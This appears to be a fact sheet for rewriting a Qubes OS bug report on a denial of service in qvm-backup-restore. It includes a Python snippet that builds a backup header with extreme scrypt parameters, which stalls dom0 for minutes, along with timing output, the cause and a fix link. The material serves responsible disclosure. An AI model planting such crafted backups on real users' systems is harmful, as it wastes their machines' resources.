# Facts: QubesOS/qubes-issues#11401 (in-place edit of our open issue)

Kind and priority: bug:low. Template: Minor bug report, the six headings exactly.
Title (new): DoS: qvm-backup-restore takes minutes to reject a crafted backup header [bug:low]
Qubes OS release line: R4.3 (qubes-core-admin-client 4.3.36)

- What the user sees: verifying or restoring a crafted backup keeps one dom0 CPU core busy at "Checking backup content..." for minutes, and only then does the tool reject the header as corrupted.
- Who hits it: a user who verifies or restores a backup that someone else could modify, for example one stored in a qube or on a USB drive. Whoever modifies `backup-header.hmac` picks its scrypt cost, and the user waits. Only CPU time is lost: nothing is decrypted or restored. The test used a local file in dom0.
- Steps (in an empty directory in dom0; run as written on 14 Dec on bare-metal Qubes OS 4.3.2):
  1. Create a backup that holds only a plain header and a `backup-header.hmac` whose scrypt parameters are `logN=14 r=8 p=2^14`:
     echo version=4 > backup-header
     python3 - <<'PY'
     import hashlib, os, struct
     h = b'scrypt\x00' + bytes([14]) + struct.pack('>II', 8, 1 << 14) + os.urandom(32)
     h += hashlib.sha256(h).digest()[:16]
     open('backup-header.hmac', 'wb').write(h + os.urandom(207 - len(h)))
     PY
     tar -cf backup.tar backup-header backup-header.hmac
     echo test > passphrase
  2. time qvm-backup-restore --verify-only --passphrase-file passphrase backup.tar
  3. For comparison, scrypt with its default limits on the same file: scrypt dec --passphrase file:passphrase backup-header.hmac /dev/null; echo rc=$?
- Expected: the tool rejects such a header right away, as scrypt itself does in step 3.
- Actual (observed, exact lines):
  $ time qvm-backup-restore --verify-only --passphrase-file passphrase backup.tar
  app: Checking backup content...
  qvm-backup-restore: error: Corrupted backup header (hmac verification failed). Is the password correct?
  real	5m34.614s
  user	5m31.696s
  $ scrypt dec --passphrase file:passphrase backup-header.hmac /dev/null; echo rc=$?
  scrypt: Decrypting file would take too much CPU time
  rc=1
- Smaller `p` values were also measured; that series stays on the proof page, not in the body. Use only the logged `5m34.614s` in the body.
- Cause: the restore tool starts scrypt with `-f`, also for the header check: https://github.com/QubesOS/qubes-core-admin-client/blob/57a4b6c6baff05217abf071452da141e5a800f33/qubesadmin/backup/restore.py#L316 (4.3.36; same on main). `-f` turns off the limits that refuse the file in step 3. It was added for #4683 so restores work on slower hardware than the backup was made on, so it can't simply be dropped.
- Limitation: tested with `--verify-only` on a local file in dom0, not a full restore or a backup read from a qube.
- Fix: our open PR QubesOS/qubes-core-admin-client#545, which checks the header's scrypt parameters before running scrypt. It also covers #11383 and #11402.
- Workaround: none tested.
- Proof page (script and raw log of exactly these steps): https://github.com/faycalbaklouti/qubes-os-security-lab/blob/d881b5025a354f1b82a12e9e132227469ff2bd6c/proofs/QubesOS__qubes-issues__11401/README.md
- Layout (council round 1): the six template headings only. Actual behavior: the observed result in one or two sentences, with at most one verbatim error line. Additional information: cause pointer, fix link, the one limitation, the proof link, then exactly one plain `<details><summary>...</summary>` fold with the command and the decisive output lines listed under Actual above; no bold summary, no other fold. Use `qube`, never `VM`. Write cross-repository links as owner/repo#N.
- No security-grounds paragraph (CPU time only; Qubes doesn't count denial of service as a security issue).
- Disclosure sentence (exact, last line): Written with AI assistance: AI models found the bug, ran the steps in dom0 of a bare-metal Qubes OS 4.3.2 system and wrote this report, with nothing checked by hand.
